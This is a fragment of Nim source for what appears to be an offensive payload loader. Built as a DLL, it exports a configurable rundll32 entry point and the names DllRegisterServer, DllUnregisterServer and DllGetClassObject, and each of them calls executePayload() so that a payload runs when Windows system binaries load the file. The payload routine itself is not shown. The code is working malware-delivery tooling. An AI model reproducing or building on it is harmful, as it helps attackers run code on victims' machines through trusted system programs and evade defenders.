# DLL ENTRY POINTS
#═══════════════════════════════════════════════════════════════

when defined(LOADER) and defined(DLL_OUTPUT):
  # Get the custom export name from compile-time define
  const dllExportName {.strdefine: "EXPORT_NAME".} = "Run"

  # Main exported function for rundll32.exe invocation
  # rundll32.exe expects: void CALLBACK EntryPoint(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow)
  proc dllMainExport(hwnd: HWND, hinst: HINSTANCE, lpszCmdLine: LPSTR, nCmdShow: int32) {.stdcall, exportc: dllExportName, dynlib.} =
    when defined(VERBOSE):
      echo &"[*] {dllExportName}() export called"
    executePayload()

  # Additional common export names for different invocation methods
  proc DllRegisterServer() {.stdcall, exportc, dynlib.} =
    when defined(VERBOSE):
      echo "[*] DllRegisterServer() called"
    executePayload()

  proc DllUnregisterServer() {.stdcall, exportc, dynlib.} =
    when defined(VERBOSE):
      echo "[*] DllUnregisterServer() called"
    executePayload()

  # Export with common COM name
  proc DllGetClassObject() {.stdcall, exportc, dynlib.} =
    when defined(VERBOSE):
      echo "[*] DllGetClassObject() called"
    executePayload()

